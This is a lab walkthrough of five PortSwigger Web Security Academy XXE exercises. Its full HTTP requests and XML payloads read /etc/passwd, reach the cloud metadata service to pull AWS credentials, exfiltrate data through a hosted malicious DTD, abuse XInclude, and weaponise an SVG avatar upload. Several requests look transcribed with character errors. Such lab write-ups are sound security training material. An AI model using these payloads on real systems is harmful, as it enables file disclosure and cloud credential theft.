# XXE - PortSwigger Web Security Academy

![XXE](images/overview/xxe.png)

﷽

## Concept

XML External Entity (XXE) injection is a vulnerability that allows an attacker to interfere with an application's processing of XML data. When the application parses XML input that contains a reference to an external entity, the parser may resolve and include the contents of a local file, a network resource, or data from an internal service. This can lead to disclosure of sensitive files, server-side request forgery (SSRF), blind data exfiltration through error messages, or denial of service.

The root cause is usually an XML parser configured to resolve external entities by default, combined with unsanitized user-supplied XML input. Prevention involves disabling external entity resolution and DTD processing in the XML parser, or using simpler data formats such as JSON that do not support entity expansion.

---

<details>
<summary>1. External entity file retrieval</summary>

**Screenshots:**

![Baseline stock check XML request](images/01-external-entity-file-retrieval/01-baseline-stockcheck-xml-request.png)
![Baseline stock response 644](images/01-external-entity-file-retrieval/02-baseline-stock-response-644.png)
![XXE etc/passwd invalid product ID](images/01-external-entity-file-retrieval/03-xxe-etc-passwd-invalid-product-id.png)

Baseline request to `/product/stock`:

```http
POST /product/stock HTTP/2
Host: 0a1c00a60ade38b58157474000100d6.web-security-academy.net
Cookie: session=noSy2rejVx066EveOPLhqyOoAsGWXDvK
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: */*
Accept-Language: en-US,en
Accept-Encoding: gzip, deflate, br
Referer: https://0a1c00a603de3eb581574740001f00d6.web-security-academy.net/product?productId=1
Content-Type: application/xml
Content-Length: 107
Origin: https://0a1c00a603de38b58157#740001f00d6.web-security-academy.net
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers

<?xml version="1.0" encoding="UTF-8"?>
<stockcheck>
<productid>
1
</productid>
<storeld>
1
</storetd>
</stockcheck>
```

Response: `200 OK` with body `644`.

XXE payload to read `/etc/passwd`:

```http
POST /product/stock HTTP/2
Host: 0a1c00a60ade38b58157474000100d6.web-security-academy.net
Cookie: session=noSy2rejVx066EveOPLhqyOoAsGWXDvK
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: */*
Accept-Language: en-US,en
Accept-Encoding: gzip, deflate, br
Referer: https://0a1c00a603de3eb581574740001f00d6.web-security-academy.net/product?productId=1
Content-Type: application/xml
Content-Length: 200
Origin: https://0a1c00a603de38b58157#740001f00d6.web-security-academy.net
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockcheck [
<!ENTITY xxe SYSTEM "file:///etc/passwd">
>
<stockcheck>
<productid>
&xxe;
</productid>
<storeld>
1
</storetd>
</stockcheck>
```

Response: `400 Bad Request` with `Invalid product ID: root:x:0:0:root:/root:/bin/bash` followed by the full `/etc/passwd` contents (daemon, bin, sys, sync, games, man, lp, mail, news, uucp, proxy, www-data, backup, list, irc, gnats, nobody, _apt, peter, carlos, user, elmer, academy, messagebus, dnsmasq, systemd-timesync).

</details>

---

<details>
<summary>2. XXE to SSRF</summary>

**Screenshots:**

![Baseline stock check XML request](images/02-xxe-to-ssrf/01-baseline-stockcheck-xml-request.png)
![Control test etc/passwd](images/02-xxe-to-ssrf/02-control-test-etc-passwd.png)
![HTTP localhost connection refused](images/02-xxe-to-ssrf/03-http-localhost-connection-refused.png)
![Metadata IP returns latest](images/02-xxe-to-ssrf/04-metadata-ip-returns-latest.png)
![Metadata latest returns meta-data](images/02-xxe-to-ssrf/05-metadata-latest-returns-meta-data.png)
![Metadata meta-data returns IAM](images/02-xxe-to-ssrf/06-metadata-meta-data-returns-iam.png)
![Metadata IAM returns security credentials](images/02-xxe-to-ssrf/07-metadata-iam-returns-security-credentials.png)
![Metadata security credentials returns admin](images/02-xxe-to-ssrf/08-metadata-security-credentials-returns-admin.png)
![Metadata admin returns credentials JSON](images/02-xxe-to-ssrf/09-metadata-admin-returns-credentials-json.png)

Baseline request:

```http
POST /product/stock HTTP/2
Host: 0ac4008a044e213b8057674c00ea00bt.web-security-academy.net
Cookie: session=3rGSCTXhY2MQfqyRJASEFX6G2MUSK2w1
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://0ac4008a044e213b8057674c00ea00bF.web-security-academy.net/product?productId=1
Content-Type: application/xml
Content-Length: 107
Origin: https://0ac4008a044e213b8057674c00ea00bF.web-security-academy.net
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers

<?xml version="1.0" encoding="UTF-8"?>
<stockcheck>
<productid>
1
</productid>
<storeld>
1
</storetd>
</stockcheck>
```

Control test reading `/etc/passwd`:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [
<!ENTITY xxe SYSTEM "file:///etc/passwd">
>
<stockcheck>
<productid>
&xxe;
</productid>
<storeld>
1
</storetd>
</stockcheck>
```

SSRF test against `http://localhost`:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [
<!ENTITY xxe SYSTEM "http://localhost">
>
<stockcheck>
<productid>
&xxe;
</productid>
<storeld>
1
</storetd>
</stockcheck>
```

Response: `XML parser exited with error: java.net.ConnectException: Connection refused`.

Metadata service enumeration via `http://169.254.169.254/`:

- `http://169.254.169.254/*` → `Invalid product ID: latest`
- `http://169.254.169.254/Latest` → `Invalid product ID: meta-data`
- `http://169.254.169.254/Latest/meta-data` → `Invalid product ID: iam`
- `http://169.254.169.254/Latest/meta-data/iam` → `Invalid product ID: security-credentials`
- `http://169.254.169.254/Latest/meta-data/iam/security-credentials` → `Invalid product ID: admin`
- `http://169.254.169.254/Latest/meta-data/iam/security-credentials/admin` → returns AWS credentials JSON:

```json
{
  "Code": "Success",
  "LastUpdated": "2026-12-14T13:03:52.3087330032Z",
  "Type": "AWS-HMAC",
  "AccessKeyId": "mEVNYKwaIB6D9rumGrge",
  "SecretAccessKey": "O2FOSmGscuLKelkSby7neZsOsqBfashyoRjMLtCU",
  "Token": "BYOSKVWLYgTSYLgwgOI998iMLF7WKYYVyjuz7rRO3QjJXjFVodPractsAcu7GsgP17WG07sfvL2010W1QLS0aKZ00SXOVCP96ferhEMShg6NIUGgqY7a0RKOekSO8cUdFnrBiqKOYNS9GWxSSNEAQMxDqZOBYhrLX7wGwkPOhfjZ1wCmtJexvQLYLveArk@8ak6GVpqToLqWnbXGiXGd5iEwANDOxEKL4yhzkMvnOCNFSMEgRHSZkZPLT4a52Aka",
  "Expiration": "2032-12-14T13:03:52.3087330032Z"
}
```

</details>

---

<details>
<summary>3. Blind XXE error messages</summary>

**Screenshots:**

![Exploit server hosted external DTD](images/06-blind-xxe-error-messages/01-exploit-server-hosted-external-dtd.png)
![Baseline stock check XML request](images/06-blind-xxe-error-messages/02-baseline-stockcheck-xml-request.png)
![Error message leaks etc/passwd](images/06-blind-xxe-error-messages/03-error-message-leaks-etc-passwd.png)

Malicious external DTD hosted on the exploit server:

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'file:///invalid/%file;'>">
%eval;
%exfil;
```

Baseline request to `/product/stock`:

```http
POST /product/stock HTTP/2
Host: 0ace00a70301755280ee9ef100110017.web-security-academy.net
Cookie: session=gcHrMOghruyGsw#zMzicOdMyDUOTSKt
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://0ace00a70301755280ee9ef1001100f7.web-security-academy.net/product?productId=1
Content-Type: application/xml
Content-Length: 107
Origin: https://0ace00a70301755280ee9ef1001100f7.web-security-academy.net
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers

<?xml version="1.0" encoding="UTF-8"?>
<stockcheck>
<productid>
1
</productid>
<storeld>
1
</storetd>
</stockcheck>
```

The lab fetches the hosted DTD, which defines `%file` reading `/etc/passwd` and `%eval` exfiltrating it through an invalid file path. The resulting XML parser error leaks `/etc/passwd` contents (root, daemon, bin, sys, sync, games, man, lp, mail, news, uucp, proxy, www-data, backup, list, irc, gnats, nobody, _apt, peter, carlos, user, elmer, academy, messagebus, dnsmasq).

</details>

---

<details>
<summary>4. XInclude file retrieval</summary>

**Screenshots:**

![Baseline product stock form request](images/07-xinclude-file-retrieval/01-baseline-product-stock-form-request.png)
![Baseline stock response 502](images/07-xinclude-file-retrieval/02-baseline-stock-response-502.png)
![XInclude etc/passwd invalid product ID](images/07-xinclude-file-retrieval/03-xinclude-etc-passwd-invalid-product-id.png)

Baseline request:

```http
POST /product/stock HTTP/2
Host: 02a900090425e84d80cbe900001000F4.web-security-academy.net
Cookie: session=CjomtYh2eNuGAPFm27hSNoBHecSbhGep
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://0aa900090425e84ds0cbe900001000F4.web-security-academy.net/product?productId=1
Content-Type: application/x-www-form-urlencoded
Content-Length: 21
Origin: https://0aas00090425e84ds0cbe900001000F4.web-security-academy.net
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers

productId=1&storeld=1
```

Response: `200 OK` with body `502`.

XInclude payload to read `/etc/passwd`:

```http
POST /product/stock HTTP/2
Host: 02a900090425e84d80cbe900001000F4.web-security-academy.net
Cookie: session=CjomtYh2eNuGAPFm27hoN9BHccSbhGep
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: https://0aas00090425e84d80cbe900001000F4.web-security-academy.net/product?productId=1
Content-Type: application/x-www-form-urlencoded
Content-Length: 117
Origin: https://0aas00090425e84d80cbe900001000F4.web-security-academy.net
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers

productId=<xi:include parse="text" href="file:///etc/passwd" xmlns:xi="http://www.w3.org/2001/XInclude"/>&storeld=1
```

Response: `400 Bad Request` with `Invalid product ID: root:x:` followed by full `/etc/passwd` contents.

</details>

---

<details>
<summary>5. XXE via image file upload</summary>

**Screenshots:**

![Exploit SVG etc/hostname payload](images/08-xxe-image-file-upload/01-exploit-svg-etc-hostname-payload.png)
![Blog comment upload exploit SVG avatar](images/08-xxe-image-file-upload/02-blog-comment-upload-exploit-svg-avatar.png)
![Comment submitted thank you](images/08-xxe-image-file-upload/03-comment-submitted-thank-you.png)
![Repeater avatar SVG hostname request](images/08-xxe-image-file-upload/04-repeater-avatar-svg-hostname-request.png)
![Avatar image renders hostname](images/08-xxe-image-file-upload/05-avatar-image-renders-hostname.png)
![Repeater avatar SVG etc/passwd request](images/08-xxe-image-file-upload/06-repeater-avatar-svg-etc-passwd-request.png)
![Avatar image renders etc/passwd](images/08-xxe-image-file-upload/07-avatar-image-renders-etc-passwd.png)
![Repeater GET avatar hostname expansion](images/08-xxe-image-file-upload/08-repeater-get-avatar-hostname-expansion.png)
![Repeater GET avatar expanded entity](images/08-xxe-image-file-upload/09-repeater-get-avatar-expanded-entity.png)

SVG XXE payload (`exploit.svg`):

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [

<!ENTITY xxe SYSTEM "file:///etc/hostname" >
>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xLink="http://www.w3.org/1999/xlink" version="1.1">

<text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```

The SVG is uploaded as a blog comment avatar (name: Peter, email: peter@burpsuite.com). The multipart/form-data request:

```http
POST /post/comment HTTP/2
Host: 0aad006a0321bd1080a485ad00f10003.web-security-academy.net
Cookie: session=hhadZ1Zs2FY1uyPCGVPFOr0vgLFUGON7
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=----geckoformboundaryd3f02950bfac7e459fadfaadc503ef3
Content-Length: 1286
Origin: https://0aad006a0321bd1080a4e8ad00f10003.web-security-academy.net
Referer: https://0aad006a0321bd1080a4e8ad00f10003.web-security-academy.net/post?postid=2
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers

------geckoformboundaryd3f02950bfac7e459fadfaadc503ef3
Content-Disposition: form-data; name="csrf"

VwcqEBb3QkDNhoPHxo0TePZS08)QXSBY

------geckoformboundaryd3f02950bfac7e459fadfaadc503ef3
Content-Disposition: form-data; name="postId"

2

------geckoformboundaryd3f02950bfac7e459fadfaadc503ef3
Content-Disposition: form-data; name="avatar"; filename="exploit.svg"
Content-Type: image/svg+xml

<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [
<!ENTITY xxe SYSTEM "file:///etc/hostname" >
>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xLink="http://www.w3.org/1999/xlink" version="1.1">
<text font-size="16" x="0" y="16">&xxe;</text>
</svg>

------geckoformboundaryd3f02950bfac7e459fadfaadc503ef3
Content-Disposition: form-data; name="email"

peter@burpsuite.com

------geckoformboundaryd3f02950bfac7e459fadfaadc503ef3
Content-Disposition: form-data; name="website"

https://0aad006a0321bd1080a485ad00f10003.web-security-academy.net

------geckoformboundaryd3f02950bfac7e459fadfaadc503ef3--
```

Response: `302 Found` to `/post/comment/confirmation?postId=2`.

The avatar renders `8f089870d308` (the hostname).

Extending the payload to read `/etc/passwd`:

```xml
<!ENTITY xxe SYSTEM "file:///etc/passwd" >
```

Retrieving the avatar:

```http
GET /post/comment/avatars?filename=4.png HTTP/2
Host: 0aad006a0321bd1080a4e5ad00f10003.web-security-academy.net
Cookie: session=hhadZ1zszFYIuyPCGVPFOr0vgLFUGON7
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: none
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
```

Response renders `root:x:0:0:root:/` (the start of `/etc/passwd`).

</details>
